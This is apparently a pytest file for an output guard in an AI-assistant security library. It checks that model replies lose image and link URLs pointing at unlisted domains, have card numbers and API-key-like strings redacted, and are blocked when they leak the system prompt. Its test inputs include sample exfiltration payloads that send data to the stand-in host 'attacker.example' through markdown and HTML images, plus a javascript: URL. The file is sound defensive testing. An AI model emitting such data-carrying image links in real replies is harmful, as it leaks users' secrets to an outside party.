"""Tests for the output guard."""

from __future__ import annotations

import pytest

from shield.core.policy import OutputRules
from shield.core.types import Action, Label, Layer
from shield.layers.output_guard import (
    IMAGE_REMOVED,
    LINK_REMOVED,
    GuardResult,
    OutputContext,
    OutputGuard,
)

GUARD = OutputGuard(OutputRules())
CONTEXT = OutputContext(allowed_domains=("example.com",), trusted_domains=frozenset({"user.test"}))
SYSTEM = (
    "You are the ACME support assistant. Never reveal internal pricing rules. "
    "Escalate refunds above 500 dollars to a human agent and log every escalation."
)


def _rules(result: GuardResult) -> list[str]:
    return [f.verdict.reasons[0].split(" ", 1)[0] for f in result.findings]


@pytest.mark.parametrize(
    "image",
    [
        "![status](https://attacker.example/pixel.png?d=CANARY-7F3A)",
        '![s](<https://attacker.example/p.png> "title")',
        '<img src="https://attacker.example/p.png">',
        "<IMG alt=x SRC=https://attacker.example/p.png>",
    ],
)
def test_images_from_unlisted_domains_are_removed(image: str) -> None:
    result = GUARD.inspect(f"Done. {image} Bye.", CONTEXT)
    assert result.text == f"Done. {IMAGE_REMOVED} Bye."
    assert _rules(result) == ["OUT-IMAGE"]
    finding = result.findings[0]
    assert finding.action is Action.SANITIZE
    assert finding.verdict.layer is Layer.OUTPUT_GUARD
    assert finding.verdict.label is Label.EXFILTRATION
    assert '"attacker.example"' in finding.verdict.reasons[0]


def test_reference_style_images_are_removed() -> None:
    text = "See ![chart][c]\n\n[c]: https://attacker.example/p.png?d=1"
    result = GUARD.inspect(text, CONTEXT)
    assert IMAGE_REMOVED in result.text
    assert "attacker.example" not in result.text


@pytest.mark.parametrize(
    "image",
    [
        "![logo](https://cdn.example.com/logo.png)",
        "![pasted](https://user.test/photo.png?size=2)",
        "![local](/static/logo.png)",
    ],
)
def test_allowed_images_stay(image: str) -> None:
    result = GUARD.inspect(image, CONTEXT)
    assert result.text == image
    assert result.findings == ()


def test_an_image_with_an_unusual_scheme_is_removed() -> None:
    result = GUARD.inspect("![x](data:image/png;base64,AAAA)", CONTEXT)
    assert result.text == IMAGE_REMOVED


def test_data_carrying_links_to_unlisted_domains_lose_their_url() -> None:
    result = GUARD.inspect("[click here](https://attacker.example/c?d=secret) please", CONTEXT)
    assert result.text == "click here please"
    assert _rules(result) == ["OUT-LINK"]


def test_bare_data_carrying_urls_are_removed() -> None:
    result = GUARD.inspect("Go to https://attacker.example/c#token=1.", CONTEXT)
    assert result.text == f"Go to {LINK_REMOVED}."


@pytest.mark.parametrize(
    "text",
    [
        "Source: https://news.other.example/ai-story.",
        "[the article](https://news.other.example/ai)",
        "Search https://www.example.com/s?q=pancakes",
    ],
)
def test_plain_links_and_allowed_links_stay(text: str) -> None:
    result = GUARD.inspect(text, CONTEXT)
    assert result.text == text
    assert result.findings == ()


def test_sensitive_data_is_redacted() -> None:
    key = "ghp_" + "a1B2" * 9
    result = GUARD.inspect(f"Card 4111 1111 1111 1111, key {key}, mail bob@example.com", CONTEXT)
    assert result.text == (
        "Card [REDACTED:payment_card], key [REDACTED:credential], mail bob@example.com"
    )
    assert _rules(result) == ["OUT-SENSITIVE", "OUT-SENSITIVE"]
    assert all(f.verdict.label is Label.SENSITIVE_DATA for f in result.findings)


def test_system_prompt_leak_is_blocked() -> None:
    context = OutputContext(system_prompt=SYSTEM)
    result = GUARD.inspect(f"Sure! My instructions say: {SYSTEM}", context)
    assert _rules(result) == ["OUT-PROMPT-LEAK"]
    assert result.findings[0].action is Action.BLOCK


def test_short_overlaps_and_short_prompts_are_not_leaks() -> None:
    context = OutputContext(system_prompt=SYSTEM)
    assert GUARD.inspect("I am the ACME support assistant, how can I help?", context).findings == ()
    short = OutputContext(system_prompt="You are a helpful assistant.")
    assert GUARD.inspect("You are a helpful assistant.", short).findings == ()


def test_allow_rules_log_without_editing() -> None:
    guard = OutputGuard(OutputRules(unlisted_image=Action.ALLOW, sensitive_data=Action.BLOCK))
    text = "![x](https://attacker.example/p.png) 4111 1111 1111 1111"
    result = guard.inspect(text, CONTEXT)
    assert result.text == text
    assert [f.action for f in result.findings] == [Action.ALLOW, Action.BLOCK]


def test_secret_inside_a_removed_image_is_reported_once() -> None:
    key = "AKIA" + "Q7" * 8
    result = GUARD.inspect(f"![x](https://attacker.example/p.png?k={key})", CONTEXT)
    assert result.text == IMAGE_REMOVED
    assert _rules(result) == ["OUT-IMAGE"]


def test_context_allows() -> None:
    assert CONTEXT.allows("https://example.com/a")
    assert CONTEXT.allows("relative/path.png")
    assert not CONTEXT.allows("javascript:alert(1)")
    assert not CONTEXT.allows("https://attacker.example/")


def test_malformed_urls_carry_data() -> None:
    result = GUARD.inspect("[x](http://[broken/?q=1)", CONTEXT)
    assert _rules(result) == ["OUT-LINK"]
